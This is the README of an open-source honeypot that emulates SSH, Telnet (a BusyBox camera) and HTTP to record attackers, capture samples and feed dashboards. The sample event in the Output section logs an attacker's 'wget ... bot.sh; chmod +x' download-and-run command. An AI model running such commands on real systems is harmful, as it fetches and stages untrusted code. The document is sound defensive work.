# Arapuca

A medium interaction SSH, Telnet and HTTP honeypot in C++20. It runs on a public
address, lets attackers in with weak credentials, records everything they do,
captures what they try to download, and ships the lot to New Relic where the
dashboards and alerts are provisioned as code.

The name is Brazilian Portuguese for a simple trap made of sticks.

**It never executes anything an attacker sends.** Every shell response is
fabricated or read out of an in memory filesystem, and CI fails the build if a
process spawning primitive appears anywhere in the sources.

[![CI](https://github.com/CarlosZambonii/arapuca/actions/workflows/ci.yml/badge.svg)](https://github.com/CarlosZambonii/arapuca/actions/workflows/ci.yml)
[![Container](https://github.com/CarlosZambonii/arapuca/actions/workflows/docker.yml/badge.svg)](https://github.com/CarlosZambonii/arapuca/actions/workflows/docker.yml)
[![CodeQL](https://github.com/CarlosZambonii/arapuca/actions/workflows/codeql.yml/badge.svg)](https://github.com/CarlosZambonii/arapuca/actions/workflows/codeql.yml)

[Leia em português](README.pt-BR.md)

---

## Demo

[Open the public map](https://carloszambonii.github.io/arapuca/) to see
aggregated telemetry and the latest export time. A simulated session writes
JSONL events, New Relic ingests them, and the exporter builds the public map.
The container runs without privileges and VirusTotal receives hash lookups.

To reproduce collection with synthetic data, follow
[Running it locally](#running-it-locally), open a test SSH session, and run
`uname -m`. Find the resulting event in `var/events.jsonl`.

## What it does

**A fake SSH server** that accepts only credentials from a list of the weak
ones real brute forcers try, and records every attempt whether it worked or
not. A session that gets in lands in a fake shell with more than forty
commands over a fabricated filesystem: a slightly neglected Ubuntu server with
plausible users, a deployed application and credentials worth stealing. The
shell interprets the POSIX sh that bots write to tell a real machine from a
decoy (variables, `$((...))`, `$(...)`, pipes, redirections, loops, functions,
here documents) and gives the answers bash gives, checked case by case against
real bash in the test suite. It does all of this inside the simulation: a
command name only ever reaches a fabricated handler. The text tools scripts
pipe through answer as on Ubuntu 22.04: awk (mawk), sed, grep, cut, sort,
uniq, tr, wc, seq, base64, expr and xargs among them, with regular expressions
on a linear time engine so a hostile pattern cannot stall the sensor.

**A fake HTTP server** with a generic admin panel at the fifteen paths
scanners actually request, and decoy files at `/.env`, `/.git/config`,
`/backup.sql`, `/wp-config.php` and others. Whatever an attacker takes from
those files is fabricated and opens nothing.

**A fake Telnet server** on port 23, where IoT botnets like Mirai go looking
for a BusyBox device rather than a server. It answers as one: the factory
default credentials those bots spray, the `/bin/busybox <applet>` probe they
fingerprint with, an ARM `uname`, and a BusyBox ash shell. The camera's ash
does not expand braces (`echo {a,b}` and `echo {1..3}` print literally)
because real BusyBox ash has no brace expansion; `set -o braceexpand` turns
it on for the session. The sensor records
FTP and TFTP requests. The capture worker downloads samples over HTTP and HTTPS.

**Malware capture.** When an attacker types `wget` or `curl` in the fake
shell, the URL is fetched on a worker thread with hard timeouts, a size cap,
and an address policy that refuses private ranges and the cloud metadata
service. The sample is quarantined as `<sha256>.zip`, encrypted, read only,
never executed, and only its hash is looked up on VirusTotal. The sensor
never sends the file anywhere; [`tools/azul_sync.py`](#azul) can copy it into
a private Azul instance from the operator's own machine.

**Enrichment.** GeoIP, MITRE ATT&CK mapping from rules in YAML, and a session
classifier that calls a session bot or likely human from its typing rhythm.

## Casa Viva: a persona that lives in time

The three services are one machine with a memory, not three scripts.
Each sensor presents a persona: its machine-id, MAC addresses, decoy
secrets and server-status counters come from its configuration, and
the state that should move with the clock does. Boot epoch, uptime,
load averages, the HTTP access counter, the last SSH logins and a
curated handful of `/tmp` files persist in `persona-state.txt` beside
the SSH host key (mode 0600, written by rename), so a restart does
not reset the story and a mark left in `/tmp` is still there at the
next login. Remembered content is data only: it is put back into the
fake filesystem and never executed.

The shell answers the probes bots use to tell a real machine from a
decoy: `find`, `ping`, `stat` and `file` work on the SSH host (ping
is staged, the neighbours in the story answer and no socket is
opened), `sudo` follows the sudo group with its password prompt
before the command runs, and `/etc/shadow` and `/root` stay closed
to non-root through every tool that reads a file. On the wire the
SSH service presents the algorithm lists and order of OpenSSH 8.9
on Ubuntu 22.04, with RSA and ECDSA host keys beside the ed25519
one; it is still libssh underneath, which is a known limit, not a
claim of byte identity. Failed logins and command answers carry
small bounded delays in the ranges the real programs show, different
per persona, so the two personas do not share one latency signature.

Sessions are also labelled `agent_compatible` when their shape
(deliberate pauses, narrating or long commands, no line editing) is
compatible with an LLM agent driving the shell. Compatible, not
detected: a person pasting long commands at a deliberate pace can
earn the label, and it is a triage hint beside the bot or human
classification, never instead of it.

The public sensor is a showcase: declared, linked from the project
page, and wearing the identity published in this repository on
purpose. A second sensor run to collect must not wear the same
face, so it generates its own persona values and keeps the filled
configuration out of git.
[`docs/SHOWCASE-AND-COLLECTION.md`](docs/SHOWCASE-AND-COLLECTION.md)
is the checklist, and the daemon refuses to start on the example
persona values from the collection template.

## Architecture

On Telnet, Arapuca presents an embedded camera running BusyBox ash. Each session has a simulated process table, `/proc`, and network state.

```mermaid
flowchart TB
    A["Attacker"]

    subgraph VPS["Oracle Cloud Always Free instance"]
        subgraph C["Container: non root, read only, no capabilities"]
            SSH["SSH honeypot<br/>libssh, port 2222"]
            TEL["Telnet honeypot<br/>BusyBox persona, port 2323"]
            HTTP["HTTP honeypot<br/>cpp-httplib, port 8080"]
            SHELL["Fake shell<br/>virtual filesystem<br/>40+ commands"]
            CAP["Capture worker<br/>isolated download<br/>quarantine"]
            ENR["Enrichment<br/>GeoIP, ATT&CK<br/>classifier"]
            BUS["Bounded event bus"]
            SINK["events.jsonl<br/>one JSON object per line"]
        end
        NRA["New Relic<br/>Infrastructure Agent"]
        LR["logrotate"]
    end

    VT["VirusTotal<br/>hash lookup only"]
    NR["New Relic<br/>logs, dashboards, alerts"]
    GH["GitHub Actions<br/>NerdGraph"]
    OUT["iocs/ and reports/"]

    A -->|"port 22"| SSH
    A -->|"port 23"| TEL
    A -->|"ports 80, 8080"| HTTP
    SSH --> SHELL
    TEL --> SHELL
    SHELL -.->|"URL seen, never fetched here"| CAP
    CAP -->|"sha256 only"| VT
    SSH --> ENR
    TEL --> ENR
    HTTP --> ENR
    CAP --> ENR
    ENR -->|"each service enriches before it publishes"| BUS
    BUS -->|"one writer thread"| SINK
    SINK --> NRA --> NR
    SINK --> LR
    NR --> GH --> OUT
```

## Safety invariants

These are the properties the design holds, not aspirations. Each one has
tests, and several are enforced structurally rather than by review.

| | Invariant | How it holds |
|---|---|---|
| S1 | Attacker input is never executed | No `system`, `exec*`, `popen`, `fork` or `wordexp` anywhere in `src/` or `include/`, nor among the daemon's imported symbols. A CI check fails the build if one appears. The shell interpreter evaluates scripts only against fabricated handlers and the in memory filesystem |
| S2 | Every attacker controlled buffer is bounded | All limits in one header, applied before allocation. The interpreter is bounded in work, wall clock time per line and per session, nesting depth and memory, with a process wide budget and a cap on runs at once. Fuzzed |
| S3 | Samples are never executable | Written mode `0400`, and the quarantine mount is `noexec` |
| S4 | The sensor never uploads a sample | The VirusTotal client has no upload function, and none can be added without changing its interface. The optional Azul sync runs off the sensor: it pulls the encrypted archives over SSH and sends them only to a private instance |
| S5 | The process is unprivileged | uid 10001, high ports, the host maps 22, 23 and 80 onto them |
| S6 | The real sshd leaves port 22 before 22 is exposed | cloud-init moves it at first boot; Ansible refuses to run if it is still there; Terraform keeps 22 closed until the container is up |
| S7 | Secrets never reach the repository | Environment variables only, with `.env.example` and a CI check for committed public addresses |
| S8 | An attacker cannot fill the disk | Quarantine byte and file caps with oldest first eviction, plus logrotate |
| S9 | The honeypot cannot be aimed at internal or metadata addresses | The resolved address is checked immediately before every connect and on every redirect |
| S10 | No channel reaches anything real | Port forwarding, X11, agent forwarding and every subsystem including SFTP are refused and recorded |

## Running it locally

Ubuntu 24.04, or anything with the same libraries. That is the only supported
base, in CI, in the container and on the VPS.

```bash
sudo apt-get install -y --no-install-recommends \
    build-essential cmake ninja-build pkg-config \
    libssl-dev libcurl4-openssl-dev \
    libssh-dev libyaml-cpp-dev libmaxminddb-dev

cmake --preset dev
cmake --build --preset dev
ctest --preset dev

./build/dev/src/arapucad --config config/arapuca.dev.yaml
```

The development configuration keeps everything writable under `./var` and
listens on unprivileged ports, so no setup and no cleanup beyond deleting that
folder.

There is also a container, built for amd64 and arm64 and signed with cosign
on publication. Verify before you run it, because the whole point of the
thing is that it sits where attackers can reach it:

```bash
cosign verify ghcr.io/carloszambonii/arapuca:latest \
  --certificate-identity-regexp '^https://github\.com/CarlosZambonii/arapuca/\.github/workflows/docker\.yml@refs/heads/main$' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
```

Then, from another terminal:

```bash
ssh -p 2222 root@127.0.0.1            # password 123456
curl http://127.0.0.1:8080/.env
tail -f var/events.jsonl | jq .
```

## Deploying it

The runtime image uses Ubuntu 24.04. The simulated SSH and HTTP banners
still present Ubuntu 22.04, and Telnet presents the camera firmware.

The signed multi-architecture container is the only binary release artifact.
Pin its manifest digest with `ARAPUCA_IMAGE_SHA256` in the Compose environment,
using the hexadecimal part after `sha256:`.

```bash
# Replace these placeholders with the existing remote-state bucket, its region,
# and distinct object keys for the OCI and New Relic Terraform roots.
export TF_STATE_BUCKET="<STATE_BUCKET>"
export TF_STATE_REGION="<STATE_REGION>"
export OCI_TF_STATE_KEY="<OCI_STATE_KEY>"
export NEWRELIC_TF_STATE_KEY="<NEWRELIC_STATE_KEY>"

# 1. Network and instance. Ports 22 and 80 stay closed.
cd deploy/terraform/oci
cp terraform.tfvars.example terraform.tfvars   # fill it in
terraform init \
  -backend-config="bucket=${TF_STATE_BUCKET}" \
  -backend-config="region=${TF_STATE_REGION}" \
  -backend-config="key=${OCI_TF_STATE_KEY}"
terraform apply

# 2. Harden the host and start the honeypot.
terraform output -raw ansible_inventory > ../../ansible/inventory/hosts.yml
cd ../../ansible
ansible-galaxy collection install -r requirements.yml
export NEW_RELIC_LICENSE_KEY=...
ansible-playbook -i inventory/hosts.yml site.yml

# The New Relic key comes from the environment, never from the command line,
# where it would sit in shell history and in every `ps` listing. The
# VirusTotal key is null by default, which keeps the installed one; to set a
# new key, put `virustotal_api_key: ...` in a local `secrets.yaml` (ignored
# by git) and pass `-e @secrets.yaml`.

# 3. Only now open the honeypot ports. This opens 22, 23, 80 and 8080: SSH on
#    22, the Telnet honeypot on 23, and the HTTP honeypot on 80 and on 8080,
#    the alt-HTTP port many scanners probe instead of 80.
cd ../terraform/oci
terraform apply -var expose_honeypot_ports=true

# 4. Dashboards and alerts.
cd ../newrelic
terraform init \
  -backend-config="bucket=${TF_STATE_BUCKET}" \
  -backend-config="region=${TF_STATE_REGION}" \
  -backend-config="key=${NEWRELIC_TF_STATE_KEY}"
terraform apply -var "api_key=$NEW_RELIC_API_KEY"
```

Step 3 is separate on purpose. Opening port 22 before the honeypot is
listening would expose the real sshd, and the Ansible play refuses to run at
all if it detects it is still there.

`docs/DEPLOYMENT.md` has the failure modes, including how to diagnose an
instance you cannot reach.

## Output

One JSON object per line, documented field by field in
[`docs/EVENT_SCHEMA.md`](docs/EVENT_SCHEMA.md):

```json
{"schema_version":1,"event_id":"01JBQ3...","event_type":"ssh.command",
 "timestamp":"2026-11-02T14:31:07.482Z","service":"ssh","sensor":"arapuca-sa-saopaulo-1",
 "src_ip":"203.0.113.45","src_port":51234,"dst_port":2222,"session_id":"01JBQ3...",
 "geo":{"country_iso":"CN","country":"China","city":"Hangzhou","asn":37963,
        "as_org":"Alibaba"},
 "mitre":{"technique_id":"T1105","technique":"Ingress Tool Transfer",
          "tactic":"Command and Control"},
 "command":"cd /tmp; wget http://198.51.100.9/bot.sh; chmod +x bot.sh",
 "command_argv0":"cd","seq":4,"since_prev_ms":11,"response_bytes":214,
 "stderr_bytes":0,"status":0,"segments":3,"unknown":false}
```

### Dashboards

Two dashboards and an alert policy with eight conditions, defined in
[`deploy/terraform/newrelic/`](deploy/terraform/newrelic/) and created by
`terraform apply`, never by hand in the console.

**Arapuca, overview**: events and unique attackers over 24 hours, successful
logins, samples captured, attacks per hour by service, sessions split into bot
and human, top source countries and networks, the passwords and usernames
being tried and the pairs that worked, commands typed, ATT&CK techniques and
tactics, HTTP paths requested, decoy files taken, captured samples with their
VirusTotal verdicts, downloads refused by the address policy, and channel
requests refused.

**Arapuca, sessions**: the longest sessions, the ones the classifier reads as
human, the command transcript newest first, the typing rhythm as a median gap
between commands, commands never seen before, and the honeypot's own health.

Screenshots are deliberately absent rather than invented: a dashboard of
fabricated numbers would misrepresent what this produces, which is the one
thing a portfolio piece must not do. They go in
[`docs/images/`](docs/images/README.md), captured from the real thing and
labelled with the window they cover.

### Live map

The page is in English and Portuguese, switched by a control in the header.
It follows the browser on a first visit and remembers the choice. Country
names come from the browser's own `Intl.DisplayNames`, so they read
idiomatically in both languages without shipping a table.

The map zooms: a wheel, a pinch or the control in its corner magnifies the
map rather than the page, a drag moves it, and the keyboard works when it has
focus. Under it, when a captured session has enough to show, a terminal
replays one attacker's commands at the gaps they actually left between them,
which is the `since_prev_ms` the classifier reads to tell a bot from a hand.
The page's link preview is `web/og.png`, rendered from
[`web/card.html`](web/card.html) by `scripts/render_social_card.sh` on every
deploy, so it shows the same data as the page; the committed copy is the
fallback, refreshed by hand after changing the card:
`./scripts/render_social_card.sh`.

[`web/`](web/) is a public page showing where the attacks come from, deployed
on GitHub Pages. It exists so the honeypot can be shared with people who do not
have a New Relic account, and so anyone reading about it can try to get in and
watch their own country appear.

The New Relic key never reaches a browser. A scheduled job runs
`tools/live_export.py` and commits `web/data/live.json`; the Pages workflow
deploys when that job finishes (a push made with the workflow token does not
trigger other workflows, so the deploy keys off the job, not the push), and
the key lives only in GitHub secrets.

What the page publishes is deliberately coarser than the IoC feed: source
addresses are shown with the host part masked, because an attacker should
recognise their own attempt while a bystander on a shared address is not
named.

The scheduled exports read their configuration from repository secrets and
variables, which a fork does not inherit; create them before enabling the
workflows, or the exports run without them:

```bash
gh secret set NEW_RELIC_ACCOUNT_ID
gh secret set NEW_RELIC_API_KEY
# The operator's own addresses, comma separated, kept out of the feed,
# the page and the report. A secret: the list names the access path.
gh secret set ARAPUCA_EXCLUDED_SOURCES
# The write deploy key the scheduled jobs push to main with; creating it is in
# docs/REPOSITORY-PROTECTION.md.
gh secret set DATA_PUSH_KEY < data_push_key
gh variable set NEW_RELIC_REGION --body US
gh variable set ARAPUCA_SENSOR_NAME --body arapuca-sa-saopaulo-1
# Older names the sensor reported under, comma separated, if it was renamed.
gh variable set ARAPUCA_SENSOR_ALIASES --body "<old-name>"
gh variable set ARAPUCA_SENSOR_LOCATION --body "<lat>,<lon>,<city>,<country>"
# When collection really started, ISO 8601; without it the page dates
# collection from the earliest retained event and says "at least".
gh variable set ARAPUCA_COLLECTING_SINCE --body "2026-11-03T00:00:00Z"
gh variable set ARAPUCA_PUBLIC_HOST --body "<public host>"
```

An unset `ARAPUCA_EXCLUDED_SOURCES` excludes nobody, so the operator's own
testing is published as attacks until it is set.

### IoC feed

[`iocs/`](iocs/) is regenerated daily and [`reports/`](reports/) weekly, both
from the sensor's own telemetry. Read the caveats in
[`iocs/README.md`](iocs/README.md) before using the addresses for anything:
they are observations with timestamps, not a blocklist.

### Azul

[Azul](https://github.com/AustralianCyberSecurityCentre/azul-dispatcher) is
the malware analysis platform of the Australian Cyber Security Centre.
[`tools/azul_sync.py`](tools/azul_sync.py) feeds it the sensor's samples,
from the machine that runs Azul, never from the sensor:

```bash
pip install --require-hashes -r tools/requirements-azul.lock
export ARAPUCA_QUARANTINE_PASSWORD=...   # if the sensor was given one
python tools/azul_sync.py sync --host ubuntu@<vps> --dispatcher http://127.0.0.1:8111
```

`pull` copies the encrypted archives and their sidecars off the VPS with
rsync over SSH (`sudo` on the remote side, because the quarantine is root
only). `push` opens each archive in memory, checks the bytes against the
archive's hash, uploads them to the dispatcher as source `arapuca` and
publishes a `sourced` binary event with the sensor, session, download URL
and capture time. The attacker's address is not sent. A state file in the
local directory records what each dispatcher was sent, and each send is
journaled before it happens, so a rerun does not send a sample twice: a run
that dies after the dispatcher accepted a sample is recorded from the
journal, and one that dies after the upload reposts only the identical
event. The one residue is an event whose confirmation was lost in transit;
whether Azul took the first copy cannot be known from here without a
server-side idempotency key, so that duplicate, if it happens, is Azul's to
deduplicate on the hash. A different Azul gets everything. After rebuilding
Azul at the same address, run `push --resend`. The dispatcher is reached
without proxies or credentials from the environment and without following
redirects, and plain `http://` is refused unless it points at this machine's
loopback (`--allow-plain-http` overrides that for a network you trust). An
archive that fails on its own side (it will not open, its hash or sidecar is
wrong) three runs in a row is set aside in `.azul-dead-letter.json` and no
longer fails the run; so is a sample the dispatcher refuses for its own
sake (413, 422), with the status recorded. `push --retry-dead` tries those
again once the cause is fixed. A refusal of the run itself (401, 403, 404:
credentials or endpoint) aborts the push at the first sample and sets
nothing aside. Other delivery failures are never set aside; three in a
row, an unreachable dispatcher, an answer that does not prove refusal, or
the run deadline ends the push. Example systemd units in `deploy/systemd/` run the
sync hourly; nothing is scheduled until the operator installs them.

`prune` deletes the local copies of samples the dispatcher already has and
that were both captured and sent more than `--older-than-days` ago (30 by
default, at least 1; `--dry-run` lists them), and, past the same age,
archives turned away for a broken sidecar and orphan sidecars. A valid
sample not yet sent is never deleted. Sent samples it deletes are recorded
in `.azul-pruned.json` under that dispatcher, and `pull` for the same
dispatcher (its `--dispatcher`, defaulting to the loopback one) leaves
those on the VPS instead of copying them back, while a pull for a
different Azul brings them back to be sent there; a never-sent archive
is not recorded, so one whose
sidecar is repaired on the VPS can return. A state file that cannot be read stops
the run instead of being taken as empty, and so does a missing local
directory; an archive whose sidecar cannot be read makes the run exit 1. The
dispatcher must have the `arapuca` source configured (`DP__EVENTS__SOURCES`).
The contract test against a real dispatcher
(`tools/tests/test_azul_contract.py`) is operator-run against a throwaway
Azul, not part of CI: no Azul runs there, and the test proves the upload
and event acceptance counters only, without reading the event back, since
no read-back endpoint is assumed.

## Project layout

```
include/arapuca/  src/        public headers and implementation
  core/                       config, events, bus, JSONL sink, limits
  enrich/                     GeoIP, ATT&CK mapping, session classifier
  ssh/                        libssh server, fake shell, virtual filesystem
  telnet/                     Telnet server, BusyBox camera, fake shell
  http/                       admin panel, decoys, request recording
  capture/                    address policy, downloader, quarantine, VirusTotal
config/                       credentials, filesystem, ATT&CK rules, decoys
  telnet_credentials.yaml     Telnet logins: factory defaults from Mirai's table
  telnet_filesystem.yaml      Telnet filesystem: XiongMai camera, BusyBox applets
deploy/                       Dockerfile, compose, cloud-init, Terraform, Ansible
tools/                        NerdGraph export and report generation
tests/                        unit, integration and fuzz targets
docs/                         event schema, deployment, dependencies
```

## Quality gates

Run the local gate, most of what CI runs, in one command.
CodeQL, the container build and the signed-image check stay in CI,
where the registry and the OIDC identity are:

```bash
./scripts/verify.sh          # formatting, both build types, sanitizers, clang-tidy
./scripts/verify.sh quick    # formatting, debug build and tests
./scripts/coverage.sh        # line and branch coverage, with an HTML report
```

The release build is not optional. GCC enables analyses under optimization
that it cannot perform at `-O0`, and a warning that only appears in a release
build once reached CI because the local gate only built the debug preset.

Every change runs through: GCC and Clang on x86_64 and arm64,
AddressSanitizer and UndefinedBehaviorSanitizer with leak detection,
ThreadSanitizer, clang-tidy at zero findings with a security oriented
profile, clang-format, CodeQL with the security extended queries, eighteen
libFuzzer targets for sixty seconds each, coverage against a floor, `ruff`
and `mypy --strict` over the Python in `tools/`, a Trivy scan of the
container image, a check that no process spawning primitive exists, and a
check that no public address was committed.

ThreadSanitizer is there because the daemon is threaded throughout: an accept
loop per service, a capture worker, a bounded bus and one sink shared between
them. AddressSanitizer cannot see a data race between any two of those.

Overnight, each fuzz target runs for ten minutes against a corpus that
accumulates between runs, which is a different exercise from the sixty second
smoke test on a pull request: one catches a regression, the other finds
something new.

Integration tests drive a real SSH client and a real HTTP client against real
servers, because a channel policy can be correct in a unit test and wrong on
the wire.

## Contributing and reporting

[`CONTRIBUTING.md`](CONTRIBUTING.md) has the gates and the conventions.
[`SECURITY.md`](SECURITY.md) says what counts as a vulnerability here, which
is narrower than it looks: getting in with a weak password is the invitation,
not a finding. [`CHANGELOG.md`](CHANGELOG.md) records what changed between
releases.

## Legal and ethical notice

Arapuca records only what is voluntarily sent to it by whoever connects. It
attacks nothing, scans nothing, and retaliates against nothing.

Before running one:

* **Run it on infrastructure you own.** A honeypot on somebody else's network
  is somebody else's problem.
* **Understand your local law** on recording connections and on publishing
  what you record. Address data may be personal data where you live.
* **The quarantine holds real malware.** Treat that directory accordingly, and
  do not copy samples onto a machine you care about.
* **The published indicators name real addresses.** Addresses get reused, and
  carrier grade NAT means one address can represent thousands of people. They
  are evidence to correlate, not a drop list.

## Attribution

IP geolocation uses the [DB-IP](https://db-ip.com) Lite databases (City and
ASN), licensed [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/). The
databases are downloaded at deploy time and refreshed monthly; they are not
redistributed in this repository or in the container image. MaxMind GeoLite2
is still supported as an alternative when a licence key is configured.

## License

MIT, see [LICENSE](LICENSE). The licence covers this project's own code, not
the geolocation databases above, which keep their own terms.
